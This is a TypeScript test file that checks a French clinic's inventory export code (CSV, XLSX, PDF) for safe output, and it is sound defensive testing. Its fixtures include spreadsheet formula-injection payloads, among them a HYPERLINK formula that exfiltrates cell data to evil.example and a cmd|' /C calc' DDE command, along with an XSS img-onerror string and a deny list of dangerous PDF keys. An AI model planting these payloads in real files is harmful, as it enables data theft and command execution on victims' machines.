import { execFileSync } from 'node:child_process';
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { strFromU8, unzipSync } from 'fflate';
import { describe, expect, it } from 'vitest';
import { csvField, toCsv } from '../../src/export/csv.js';
import { toPdf } from '../../src/export/pdf.js';
import { cleanText, escapeXml, sanitizeCell } from '../../src/export/sanitize.js';
import type { ReportDocument } from '../../src/export/types.js';
import { columnRef, sheetName, toXlsx } from '../../src/export/xlsx.js';

const INJECTIONS = [
  '=HYPERLINK("http://evil.example/?x="&A1,"Cliquez")',
  '+1+1',
  '-2+3',
  '@SUM(A1:A2)',
  '\t=1+1',
  '\r=1+1',
  '＝1+1',
  '＋1',
  '－1',
  '＠SUM(A1)',
  '  =1+1',
  ' =cmd|" /C calc"!A0',
];

function sampleDoc(overrides: Partial<ReportDocument> = {}): ReportDocument {
  return {
    id: 'stock',
    title: 'Inventaire du stock',
    cabinetName: 'Cabinet <Test> & Co',
    generatedAt: '27/11/2026 09:00',
    generatedBy: 'Dr Martin',
    meta: ['Emplacement : Réserve'],
    columns: [
      { key: 'product', label: 'Produit', type: 'text', weight: 4 },
      { key: 'qty', label: 'Quantité', type: 'int', weight: 1 },
      { key: 'state', label: 'État', type: 'text', weight: 2 },
    ],
    rows: [
      ['Paracétamol 500 mg', 12, 'OK'],
      ['<img src=x onerror=alert(1)>', 3, 'Stock bas'],
      ['Morphine 10 mg [STUPÉFIANT]', 0, 'Rupture'],
      ...INJECTIONS.map((v, i) => [v, i, null] as [string, number, null]),
      ['Texte; avec "guillemets"\net retour', -4, 'Périmé'],
    ],
    narcotic: true,
    ...overrides,
  };
}

/** Vérification minimale de bonne formation XML (balises équilibrées, entités valides). */
function assertWellFormedXml(xml: string): void {
  expect(xml.startsWith('<?xml')).toBe(true);
  // eslint-disable-next-line no-control-regex
  expect(/[\u0000-\u0008\u000B\u000C\u000E-\u001F]/.test(xml)).toBe(false);
  expect(/&(?!(amp|lt|gt|quot|apos|#\d+|#x[0-9a-fA-F]+);)/.test(xml)).toBe(false);
  const body = xml.replace(/^<\?xml[^>]*\?>/, '');
  const stack: string[] = [];
  const tag = /<(\/?)([A-Za-z_][\w:.-]*)((?:\s+[\w:.-]+="[^"<]*")*)\s*(\/?)>/g;
  let last = 0;
  let m: RegExpExecArray | null;
  while ((m = tag.exec(body))) {
    expect(body.slice(last, m.index)).not.toMatch(/[<>]/);
    last = tag.lastIndex;
    const [, close, name, , selfClose] = m;
    if (selfClose) continue;
    if (close) expect(stack.pop()).toBe(name);
    else stack.push(name!);
  }
  expect(body.slice(last).trim()).toBe('');
  expect(stack).toEqual([]);
}

/**
 * Vrai si `pdftotext` s'exécute réellement (et pas seulement s'il est trouvé par `which` : sous
 * Git Bash, `which` rend un chemin MSYS comme `/ucrt64/bin/pdftotext` inutilisable par Node).
 */
function hasPdftotext(): boolean {
  try {
    execFileSync('pdftotext', ['-v'], { stdio: 'ignore', timeout: 10_000 });
    return true;
  } catch {
    return false;
  }
}

describe('sanitize', () => {
  it.each(INJECTIONS)('neutralise la formule %j', (value) => {
    const out = sanitizeCell(value);
    expect(out.startsWith("'")).toBe(true);
  });

  it('laisse intacts les textes ordinaires', () => {
    expect(sanitizeCell('Paracétamol')).toBe('Paracétamol');
    expect(sanitizeCell('Lot A-12')).toBe('Lot A-12');
    expect(sanitizeCell('')).toBe('');
  });

  it('retire les caractères interdits en XML et normalise en NFC', () => {
    expect(cleanText('a\u0000b\u0007c￾d')).toBe('abcd');
    expect(cleanText('é')).toBe('é');
    expect(cleanText('x\uD800y')).toBe('xy');
    expect(escapeXml(`<a href="x">'&'</a>`)).toBe(
      '&lt;a href=&quot;x&quot;&gt;&apos;&amp;&apos;&lt;/a&gt;',
    );
  });
});

describe('CSV', () => {
  it('UTF-8 avec BOM, séparateur ;, guillemets RFC 4180, CRLF', () => {
    const buf = toCsv(sampleDoc());
    expect([...buf.subarray(0, 3)]).toEqual([0xef, 0xbb, 0xbf]);
    const text = buf.toString('utf8').slice(1);
    const lines = text.split('\r\n');
    expect(lines[0]).toBe('Cabinet <Test> & Co');
    expect(lines[1]).toBe('Inventaire du stock');
    expect(lines[2]).toBe('Édité le 27/11/2026 09:00 par Dr Martin');
    expect(text).toContain('Produit;Quantité;État');
    expect(text).toContain('Paracétamol 500 mg;12;OK');
    expect(text).toContain('"Texte; avec ""guillemets""\net retour";-4;Périmé');
    expect(text).toContain('stupéfiants');
  });

  it('aucune cellule ne commence par un caractère de formule', () => {
    const text = toCsv(sampleDoc()).toString('utf8').slice(1);
    for (const line of text.split('\r\n')) {
      for (const cell of line.split(';')) {
        const unquoted = cell.startsWith('"') ? cell.slice(1) : cell;
        expect(unquoted).not.toMatch(/^[=+@\t\r＝＋－＠]/);
        // `-4` est un nombre : seul cas admis d'un « - » initial.
        if (unquoted.startsWith('-')) expect(unquoted).toMatch(/^-\d+$/);
      }
    }
  });

  it('nombres émis comme nombres, null vide', () => {
    expect(csvField(42)).toBe('42');
    expect(csvField(-3)).toBe('-3');
    expect(csvField(null)).toBe('');
    expect(csvField(Number.NaN)).toBe('');
    expect(csvField('-3')).toBe("'-3");
  });
});

describe('xlsx', () => {
  it('produit une archive OOXML valide sans formule', () => {
    const bytes = toXlsx(sampleDoc(), new Date('2026-11-27T08:00:00.000Z'));
    expect([...bytes.subarray(0, 4)]).toEqual([0x50, 0x4b, 0x03, 0x04]);
    const files = unzipSync(bytes);
    expect(Object.keys(files).sort()).toEqual(
      [
        '[Content_Types].xml',
        '_rels/.rels',
        'docProps/app.xml',
        'docProps/core.xml',
        'xl/_rels/workbook.xml.rels',
        'xl/styles.xml',
        'xl/workbook.xml',
        'xl/worksheets/sheet1.xml',
      ].sort(),
    );
    for (const [name, content] of Object.entries(files)) {
      const xml = strFromU8(content);
      assertWellFormedXml(xml);
      expect(xml, name).not.toMatch(/<f[\s>]/);
      expect(xml, name).not.toMatch(/vbaProject|macro/i);
    }
    const sheet = strFromU8(files['xl/worksheets/sheet1.xml']!);
    expect(sheet).toContain('t="inlineStr"');
    expect(sheet).not.toContain('t="s"');
    expect(sheet).toContain('&lt;img src=x onerror=alert(1)&gt;');
    expect(sheet).toContain('&apos;=HYPERLINK(&quot;http://evil.example/?x=&quot;&amp;A1');
    expect(sheet).toMatch(/<c r="B\d+"><v>12<\/v><\/c>/);
    // Toute chaîne de cellule commençant par un caractère de formule est préfixée.
    for (const m of sheet.matchAll(/<t xml:space="preserve">([^<]*)<\/t>/g)) {
      expect(m[1]).not.toMatch(/^[=+\-@\t\r＝＋－＠]/);
    }
    const ct = strFromU8(files['[Content_Types].xml']!);
    expect(ct).toContain('spreadsheetml.sheet.main+xml');
    expect(ct).not.toContain('macroEnabled');
  });

  it('références de colonnes et noms de feuille', () => {
    expect(columnRef(0)).toBe('A');
    expect(columnRef(25)).toBe('Z');
    expect(columnRef(26)).toBe('AA');
    expect(columnRef(701)).toBe('ZZ');
    expect(sheetName('Stock [a]: b/c?*')).toBe('Stock  a   b c');
    expect(sheetName('x'.repeat(40))).toHaveLength(31);
    expect(sheetName('')).toBe('Export');
  });

  it("s'ouvre avec LibreOffice (si installé)", { timeout: 120_000 }, (ctx) => {
    let soffice = '';
    try {
      soffice = execFileSync('which', ['soffice'], { encoding: 'utf8' }).trim();
    } catch {
      ctx.skip();
    }
    const dir = mkdtempSync(join(tmpdir(), 'gs-xlsx-'));
    try {
      writeFileSync(join(dir, 'stock.xlsx'), toXlsx(sampleDoc()));
      execFileSync(
        soffice,
        [
          `-env:UserInstallation=file://${dir}/profile`,
          '--headless',
          '--convert-to',
          'csv:Text - txt - csv (StarCalc):59,34,76',
          '--outdir',
          dir,
          join(dir, 'stock.xlsx'),
        ],
        { stdio: 'ignore', timeout: 100_000 },
      );
      const csv = readFileSync(join(dir, 'stock.csv'), 'utf8');
      expect(csv).toContain('Paracétamol 500 mg;12;OK');
      expect(csv).toContain(`'=HYPERLINK`);
      expect(csv).not.toMatch(/Cliquez;/);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });
});

describe('PDF', () => {
  it('produit un PDF avec police embarquée, sans lien ni JavaScript', async () => {
    const many = Array.from(
      { length: 120 },
      (_, i) => [`Produit ${i}`, i, 'OK'] as [string, number, string],
    );
    const pdf = await toPdf(sampleDoc({ rows: [...sampleDoc().rows, ...many] }));
    const raw = pdf.toString('latin1');
    expect(raw.startsWith('%PDF-1.7')).toBe(true);
    expect(raw.trimEnd().endsWith('%%EOF')).toBe(true);
    expect(raw).toMatch(/AtkinsonHyperlegible/);
    expect(raw).toMatch(/\/FontFile2|\/FontFile3|\/FontFile /);
    for (const forbidden of [
      '/JavaScript',
      '/JS ',
      '/URI',
      '/Launch',
      '/EmbeddedFile',
      '/OpenAction',
    ]) {
      expect(raw).not.toContain(forbidden);
    }
    expect((raw.match(/\/Type \/Page\b/g) ?? []).length).toBeGreaterThan(1);
  });

  it('en-tête, pied de page et mention stupéfiants lisibles (si pdftotext est installé)', async (ctx) => {
    if (!hasPdftotext()) ctx.skip();
    const bin = 'pdftotext';
    const dir = mkdtempSync(join(tmpdir(), 'gs-pdf-'));
    try {
      writeFileSync(join(dir, 'r.pdf'), await toPdf(sampleDoc()));
      const text = execFileSync(bin, ['-layout', join(dir, 'r.pdf'), '-'], { encoding: 'utf8' });
      expect(text).toContain('Cabinet <Test> & Co');
      expect(text).toContain('Dr Martin');
      expect(text).toContain('Page 1 / 1');
      expect(text).toContain('<img src=x onerror=alert(1)>');
      expect(text).toContain('registre officiel');
      expect(text).toContain('Paracétamol');
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it('sans stupéfiant : pas de mention', async (ctx) => {
    if (!hasPdftotext()) ctx.skip();
    const bin = 'pdftotext';
    const dir = mkdtempSync(join(tmpdir(), 'gs-pdf-'));
    try {
      writeFileSync(join(dir, 'r.pdf'), await toPdf(sampleDoc({ narcotic: false, rows: [] })));
      const text = execFileSync(bin, [join(dir, 'r.pdf'), '-'], { encoding: 'utf8' });
      expect(text).not.toContain('stupéfiants');
      expect(text).toContain('Aucune ligne.');
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });
});
